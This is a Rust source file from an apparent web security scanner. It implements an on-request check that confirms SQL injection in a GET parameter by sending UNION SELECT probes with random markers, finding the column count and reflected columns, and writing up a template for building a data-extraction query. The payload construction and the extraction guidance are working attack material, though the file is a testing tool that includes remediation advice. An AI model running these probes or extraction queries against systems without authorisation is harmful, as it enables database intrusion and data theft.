//! Operator-requested confirmation that a GET query value controls a SQL
//! `UNION SELECT`: random markers chosen by the scanner must come back in the
//! response through the query result, twice, without the payload being echoed.
//!
//! This is not part of any automatic audit profile. It sends up to
//! `max_probes` requests to one recorded endpoint and reports the closing
//! context, the column count and the columns whose values are returned, so a
//! person or agent can write an extraction query without guessing.
//! Limits: GET query values only, string markers in every column (databases
//! that reject mixed column types need manual work), at most 20 columns.

use crate::events::NodeEvent;
use crate::scanner::{bounded_text_body, mutate_query_param, sql_error_signature, ActiveScanRequest};
use crate::scanner_dispatch::{ActiveProbeDispatcher, ProbeDispatch};
use serde::{Deserialize, Serialize};
use spidertron_core::attribution::{new_id, now_ms, ActorAttribution};
use spidertron_store::{FindingRecord, ProjectStore};
use std::sync::Arc;
use tokio::sync::broadcast;

pub const SQL_UNION_CHECK_ID: &str = "active.sql_union_marker_extraction";
const MAX_COLUMNS: usize = 20;
const MAX_CANDIDATE_CONTEXTS: usize = 3;
const STRING_CONTEXTS: [&str; 7] = ["'", "')", "'))", "')))", "\"", "\")", "\"))"];
const NUMERIC_CONTEXTS: [&str; 3] = ["", ")", "))"];

#[derive(Debug, Clone, Deserialize)]
pub struct SqlUnionRequest {
    pub project_id: String,
    pub exchange_id: String,
    /// Query parameter name; the first valued one when absent.
    #[serde(default)]
    pub parameter: Option<String>,
    #[serde(default)]
    pub max_probes: Option<usize>,
    pub attribution: ActorAttribution,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "snake_case")]
pub enum SqlUnionStatus {
    /// Markers came back through a UNION twice.
    Confirmed,
    /// Every context probe behaved the same, so the value does not look like SQL syntax.
    NotSyntaxSensitive,
    /// The value is syntax-sensitive but no marker came back.
    NotConfirmed,
    /// The endpoint or parameter cannot be tested by this check.
    Skipped,
    /// The request budget, scope or pool stopped the check early.
    Incomplete,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct SqlUnionReport {
    pub check_id: String,
    pub baseline_exchange_id: String,
    pub parameter: Option<String>,
    pub status: SqlUnionStatus,
    pub reason: String,
    pub probes_sent: usize,
    /// Characters that close the original SQL context, for example `'))`.
    pub context_prefix: Option<String>,
    pub column_count: Option<usize>,
    /// 1-based UNION columns whose value appears in the response.
    pub reflected_columns: Vec<usize>,
    /// Decoded parameter value with `{1}`..`{n}` where column expressions go.
    pub value_template: Option<String>,
    /// The exchange that returned the second set of markers.
    pub example_exchange_id: Option<String>,
    pub probe_exchange_ids: Vec<String>,
    pub finding: Option<FindingRecord>,
}

fn encode(value: &str) -> String {
    let mut out = String::with_capacity(value.len() * 3);
    for byte in value.bytes() {
        if byte.is_ascii_alphanumeric() || matches!(byte, b'-' | b'_' | b'.' | b'~') {
            out.push(byte as char);
        } else {
            out.push_str(&format!("%{byte:02X}"));
        }
    }
    out
}

/// Three random characters. Markers stay short because applications often cap the length
/// of a search value, and a twenty-column probe has to fit under that cap; two independent
/// tags must both come back before anything is reported.
fn tag() -> String {
    let id = new_id().replace('-', "");
    let letter = (b'g' + id.as_bytes()[0] % 20) as char;
    format!("{letter}{}", &id[1..3])
}

fn marker(tag: &str, column: usize) -> String {
    format!("{tag}{column:02}")
}

/// The decoded value for a UNION probe; `columns` gives each column expression.
pub(crate) fn union_value(head: &str, context: &str, columns: &[String]) -> String {
    format!("{head}{context} UNION SELECT {}-- -", columns.join(","))
}

fn marker_columns(tag: &str, count: usize) -> Vec<String> {
    (1..=count).map(|column| format!("'{}'", marker(tag, column))).collect()
}

/// Columns of `tag` present in `body`, unless the body echoes the SQL text itself.
pub(crate) fn returned_columns(body: &str, tag: &str, count: usize) -> Vec<usize> {
    let lower = body.to_ascii_lowercase();
    let first = marker(tag, 1);
    let echoed = ["select '", "select%20%27", "select+%27", "select &#39;", "select &#x27;", "select \\u0027"]
        .iter()
        .any(|prefix| lower.contains(&format!("{prefix}{first}")));
    if echoed {
        return Vec::new();
    }
    // Every column of a returned row has to be accounted for by its own marker, and a
    // marker inside a longer word or number is not one.
    (1..=count)
        .filter(|column| {
            let needle = marker(tag, *column);
            body.match_indices(&needle).any(|(at, _)| {
                let before = body[..at].bytes().next_back();
                let after = body[at + needle.len()..].bytes().next();
                !before.is_some_and(|byte| byte.is_ascii_alphanumeric()) && !after.is_some_and(|byte| byte.is_ascii_alphanumeric())
            })
        })
        .collect()
}

fn first_valued_parameter(query: &str) -> Option<(String, String)> {
    query.split('&').filter_map(|part| part.split_once('='))
        .find(|(name, value)| !name.is_empty() && !value.is_empty())
        .map(|(name, value)| (name.to_string(), value.to_string()))
}

pub async fn run_sql_union_confirmation(
    store: Arc<dyn ProjectStore>,
    events: broadcast::Sender<NodeEvent>,
    req: SqlUnionRequest,
) -> Result<SqlUnionReport, String> {
    let base = store
        .get_exchange(&req.project_id, &req.exchange_id)
        .map_err(|error| error.to_string())?
        .ok_or_else(|| format!("exchange {} not found", req.exchange_id))?;
    let max_probes = req.max_probes.unwrap_or(80).clamp(1, 200);
    let mut report = SqlUnionReport {
        check_id: SQL_UNION_CHECK_ID.into(),
        baseline_exchange_id: base.summary.id.clone(),
        parameter: req.parameter.clone(),
        status: SqlUnionStatus::Skipped,
        reason: String::new(),
        probes_sent: 0,
        context_prefix: None,
        column_count: None,
        reflected_columns: Vec::new(),
        value_template: None,
        example_exchange_id: None,
        probe_exchange_ids: Vec::new(),
        finding: None,
    };
    if !base.summary.method.eq_ignore_ascii_case("GET") {
        report.reason = "only recorded GET requests are supported".into();
        return Ok(report);
    }
    let selected = match &req.parameter {
        Some(name) => base.summary.query.split('&').filter_map(|part| part.split_once('='))
            .find(|(candidate, _)| candidate == name)
            .map(|(name, value)| (name.to_string(), value.to_string())),
        None => first_valued_parameter(&base.summary.query),
    };
    let Some((param, original)) = selected else {
        report.reason = "the recorded request has no such query parameter".into();
        return Ok(report);
    };
    report.parameter = Some(param.clone());
    let Some(baseline_status) = base.summary.status_code.filter(|status| (200..300).contains(status)) else {
        report.reason = "the recorded response is not a 2xx baseline".into();
        return Ok(report);
    };

    let scan_request = ActiveScanRequest {
        project_id: req.project_id.clone(),
        exchange_id: req.exchange_id.clone(),
        attribution: req.attribution.clone(),
        allow_state_changing: false,
    };
    let dispatcher = ActiveProbeDispatcher {
        store: Arc::clone(&store),
        events: events.clone(),
        request: &scan_request,
        baseline: &base,
        rate_gate: None,
        cancelled: None,
    };
    let numeric = !original.is_empty() && original.bytes().all(|byte| byte.is_ascii_digit());
    // A string head that matches nothing keeps original rows out of the result.
    let head = if numeric { original.clone() } else { tag() };
    let contexts: Vec<&str> = if numeric {
        NUMERIC_CONTEXTS.iter().chain(STRING_CONTEXTS.iter()).copied().collect()
    } else {
        STRING_CONTEXTS.to_vec()
    };

    // Sends one probe; Ok(None) means the check has to stop and `report` says why.
    macro_rules! probe {
        ($value:expr) => {{
            if report.probes_sent >= max_probes {
                report.status = SqlUnionStatus::Incomplete;
                report.reason = format!("request budget of {max_probes} exhausted");
                return Ok(report);
            }
            let raw = mutate_query_param(&base.req_raw, &param, &encode(&$value));
            match dispatcher.send(raw).await? {
                ProbeDispatch::Sent(outcome) => {
                    report.probes_sent += 1;
                    report.probe_exchange_ids.push(outcome.exchange.id.clone());
                    let body = bounded_text_body(&outcome.raw_response).unwrap_or_default();
                    (outcome.exchange, body)
                }
                ProbeDispatch::Stopped { reason, outcome, .. } => {
                    if let Some(outcome) = outcome {
                        report.probes_sent += 1;
                        report.probe_exchange_ids.push(outcome.exchange.id);
                    }
                    report.status = SqlUnionStatus::Incomplete;
                    report.reason = reason;
                    return Ok(report);
                }
            }
        }};
    }

    let mut candidates = Vec::new();
    let mut failures = 0usize;
    for context in &contexts {
        let (exchange, body) = probe!(format!("{head}{context}-- -"));
        if exchange.status_code == Some(baseline_status) && sql_error_signature(&body).is_none() {
            candidates.push(*context);
        } else {
            failures += 1;
        }
    }
    // A bare numeric value is valid on every target, so it does not count as evidence.
    let informative = candidates.iter().filter(|context| !context.is_empty()).count();
    if failures == 0 {
        report.status = SqlUnionStatus::NotSyntaxSensitive;
        report.reason = "every quote and parenthesis variant returned the baseline status without a database error".into();
        return Ok(report);
    }
    if candidates.is_empty() || (informative == 0 && !numeric) {
        report.status = SqlUnionStatus::NotConfirmed;
        report.reason = "no quote or parenthesis variant closed the context cleanly".into();
        return Ok(report);
    }

    // A digit-only value may sit inside a quoted string, where every unquoted variant is
    // harmless text and "succeeds". A quote variant that closes cleanly while its siblings
    // fail is the stronger evidence, so those are tried first.
    candidates.sort_by_key(|context| !context.contains(['\'', '"']));
    for context in candidates.into_iter().take(MAX_CANDIDATE_CONTEXTS) {
        for count in 1..=MAX_COLUMNS {
            let first_tag = tag();
            let (exchange, body) = probe!(union_value(&head, context, &marker_columns(&first_tag, count)));
            if exchange.status_code != Some(baseline_status) {
                continue;
            }
            let first = returned_columns(&body, &first_tag, count);
            if first.is_empty() {
                continue;
            }
            let second_tag = tag();
            let (confirm, confirm_body) = probe!(union_value(&head, context, &marker_columns(&second_tag, count)));
            let second = returned_columns(&confirm_body, &second_tag, count);
            let stale = !returned_columns(&confirm_body, &first_tag, count).is_empty();
            let reflected: Vec<usize> = first.iter().copied().filter(|column| second.contains(column)).collect();
            if confirm.status_code != Some(baseline_status) || reflected.is_empty() || stale {
                continue;
            }
            let placeholders: Vec<String> = (1..=count).map(|column| format!("{{{column}}}")).collect();
            let template = union_value(&head, context, &placeholders);
            report.status = SqlUnionStatus::Confirmed;
            report.reason = "two independent sets of random markers were returned through UNION SELECT".into();
            report.context_prefix = Some(context.to_string());
            report.column_count = Some(count);
            report.reflected_columns = reflected.clone();
            report.value_template = Some(template.clone());
            report.example_exchange_id = Some(confirm.id.clone());
            let columns = reflected.iter().map(usize::to_string).collect::<Vec<_>>().join(", ");
            let record = FindingRecord {
                id: new_id(), project_id: req.project_id.clone(),
                exchange_id: Some(confirm.id.clone()), rule_id: SQL_UNION_CHECK_ID.into(),
                title: "Query parameter controls a SQL UNION SELECT whose values are returned".into(),
                severity: "high".into(), category: "sql_injection".into(), confidence: "high".into(),
                description: format!(
                    "Query parameter `{param}` at {}:{}{} accepts `{context}` to close the SQL context and a UNION SELECT with {count} columns. Values placed in column(s) {columns} are returned in the response. Decoded value template: `{template}`. Put an expression in a returned column, any constant in the others, add `FROM <table>` before the comment, and URL-encode the value.",
                    base.summary.host, base.summary.port, base.summary.path,
                ),
                evidence: format!(
                    "Value template: {template} | returned column(s): {columns} of {count}. Baseline exchange #{} ({}). Probes #{} ({}) and #{} ({}) each returned their own random markers in column(s) {columns} with status {baseline_status}; the SQL text itself was not echoed and the first markers were absent from the second response.",
                    base.summary.sequence_num, base.summary.id, exchange.sequence_num, exchange.id, confirm.sequence_num, confirm.id,
                ),
                remediation: "Bind the value as a query parameter instead of concatenating it into SQL text.".into(),
                status: "open".into(), actor_name: req.attribution.actor_name.clone(),
                actor_kind: req.attribution.actor_kind.clone(), task_id: req.attribution.task_id.clone(),
                created_at_ms: now_ms(),
            };
            if let Ok(saved) = store.insert_finding(&record) {
                let _ = events.send(NodeEvent::FindingRecorded(saved.clone()));
                report.finding = Some(saved);
            }
            return Ok(report);
        }
    }
    report.status = SqlUnionStatus::NotConfirmed;
    report.reason = format!("the value is syntax-sensitive, but no marker was returned with 1 to {MAX_COLUMNS} columns");
    Ok(report)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn probe_values_and_marker_detection() {
        assert_eq!(encode("a')) UNION-- -"), "a%27%29%29%20UNION--%20-");
        let value = union_value("x", "'))", &marker_columns("kq7a", 2));
        assert_eq!(value, "x')) UNION SELECT 'kq7a01','kq7a02'-- -");
        assert_eq!(returned_columns("[{\"id\":\"kq7a01\",\"n\":\"kq7a03\"}]", "kq7a", 3), vec![1, 3]);
        assert!(returned_columns("nothing", "kq7a", 3).is_empty());
        // Part of a longer token is not a marker.
        assert!(returned_columns("skq7a01 kq7a020 xkq7a03x", "kq7a", 3).is_empty());
        // A page that prints the query back is not a result row.
        for echo in ["bad: x')) UNION SELECT 'kq7a01','kq7a02'-- -", "q=UNION%20SELECT%20%27kq7a01%27",
                     "<b>union select &#39;kq7a01&#39;</b>"] {
            assert!(returned_columns(echo, "kq7a", 2).is_empty(), "{echo}");
        }
        // Twenty columns fit in a 200-character value with the deepest context.
        let longest = union_value(&tag(), "')))", &marker_columns(&tag(), 20));
        assert!(longest.len() <= 200 && tag().len() == 3 && tag().as_bytes()[0].is_ascii_lowercase(), "{}", longest.len());
        assert_eq!(first_valued_parameter("a=&q=x&z=1"), Some(("q".into(), "x".into())));
        assert_ne!(tag(), tag());
    }
}
